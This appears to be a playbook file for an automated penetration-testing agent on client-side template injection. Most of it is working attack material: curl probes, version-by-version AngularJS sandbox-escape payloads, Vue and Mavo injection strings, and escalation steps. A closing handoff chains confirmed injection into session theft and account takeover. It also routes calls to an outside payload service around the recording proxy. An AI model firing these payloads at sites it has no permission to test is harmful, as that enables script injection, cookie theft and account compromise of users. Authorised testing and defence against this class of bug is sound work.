# Client-Side Template Injection (CSTI)

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=template-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Client-Side Template Injection (CSTI) occurs when user input is embedded into client-side
templates (AngularJS, Vue.js, Mavo, etc.) that evaluate expressions in the browser.
Unlike SSTI (server-side), CSTI executes in the victim's browser and can lead to XSS.

The key difference from regular XSS: the application may properly HTML-encode output, but the
client-side template engine re-parses the DOM and evaluates template expressions like `{{}}`.

## When to Use

- Application uses AngularJS (1.x), Vue.js (2.x with runtime compiler), or similar template engines
- User input is reflected in areas processed by template directives
- HTML-encoded output still gets evaluated as template expression
- CSP may allow `unsafe-eval` (required for some template engines)

## Phase 1 — Detect Template Engine

```bash
# Check for AngularJS
curl -s "$TARGET" | grep -iE "angular\.js|angular\.min\.js|ng-app|ng-controller"

# Check for Vue.js
curl -s "$TARGET" | grep -iE "vue\.js|vue\.min\.js|v-bind|v-model|v-if"

# Check for Mavo
curl -s "$TARGET" | grep -iE "mavo\.js|mv-app|mv-storage"

# Template expression probe — inject into every reflected parameter
curl -s "$TARGET/?q={{7*7}}" | grep -c "49"
curl -s "$TARGET/?q=\${7*7}" | grep -c "49"
curl -s "$TARGET/?q=[%7*7%]" | grep -c "49"  # Mavo syntax
```

## Phase 2 — AngularJS CSTI Payloads (1.x)

```javascript
// Basic expression evaluation
{{7*7}}                    // Returns 49 if vulnerable
{{constructor.constructor('return 1')()}}

// AngularJS sandbox escape (version-dependent)
// v1.0.1-1.1.5:
{{constructor.constructor('alert(1)')()}}

// v1.2.0-1.2.1:
{{'a]'.constructor.prototype.charAt=[].join;$eval('x]alert(1)//');}}

// v1.2.2-1.2.5:
{{'a]'.constructor.prototype.charAt=[].join;eval('x]alert(1)//');}}

// v1.3.0:
{{!ready&&(ready=true)&&(
  !call?call=({}).toString.constructor('alert(1)')():0
)}}

// v1.3.1-1.3.2:
{{a]'b]'.constructor.prototype.charAt=[].join;$eval('x]alert(1)');}}

// v1.4.0-1.4.9:
{{'a]'.constructor.prototype.charAt=[].join;$eval('x]alert(1)//');}}

// v1.5.0-1.5.8:
{{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x]alert(1)');}}

// v1.5.9-1.5.11:
{{c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply;c.$eval=b;op=$root.$$phase;$root.$$phase=null;od=$root.$digest;$root.$digest=({}).toString;C=c.$apply(c);$root.$$phase=op;$root.$digest=od;B=C(b,c,b);$root.$log=B(a]('alert(1)')};$root.$log()}}

// v1.6.0+ (sandbox removed — direct execution):
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
```

## Phase 3 — Vue.js CSTI Payloads

```javascript
// Vue 2.x (runtime compiler mode — template compilation in browser)
{{constructor.constructor('alert(1)')()}}
{{_c.constructor('alert(1)')()}}

// Vue 2.x with v-html directive (if input lands in v-html)
<img src=x onerror=alert(1)>

// Vue 3.x (usually not vulnerable — compilation at build time)
// But if using runtime compiler:
{{$el.ownerDocument.defaultView.alert(1)}}
```

## Phase 4 — Mavo CSTI

```javascript
// Mavo expression syntax
[7*7]                              // Returns 49
[self.alert(1)]                    // Direct JS execution
[''['constructor']['constructor']('alert(1)')()]
```

## Phase 5 — Validation

```bash
# Step 1: Detect template engine and version
curl -s "$TARGET" | grep -oP 'angular[.\w]*\.js[^"]*' | head -3

# Step 2: Inject basic expression
curl -s "$TARGET/?name={{7*7}}" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem | grep "49"

# Step 3: Escalate to code execution
curl -s "$TARGET/?name={{constructor.constructor('alert(document.domain)')()" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# Step 4: Verify in browser — template expressions need DOM evaluation
```

## Severity Classification

| Finding | Severity |
|---|---|
| CSTI → XSS with JS execution (stored) | High–Critical |
| CSTI → XSS with JS execution (reflected) | Medium–High |
| Template expression evaluated but no sandbox escape | Low |
| Template engine detected, no injection point | Informational |

## References

- HackTricks: Client Side Template Injection (CSTI)
- PortSwigger: Client-side template injection
- AngularJS sandbox escape history (Gareth Heyes / PortSwigger)
- Lewis Ardern: CSTI in the wild

## Handoff

After confirming CSTI:
- Treat as XSS subclass → chain with `xss` for session theft, account takeover
- Chain with `account-takeover` if cookie theft is possible
- Run `triage-validation` on the finding
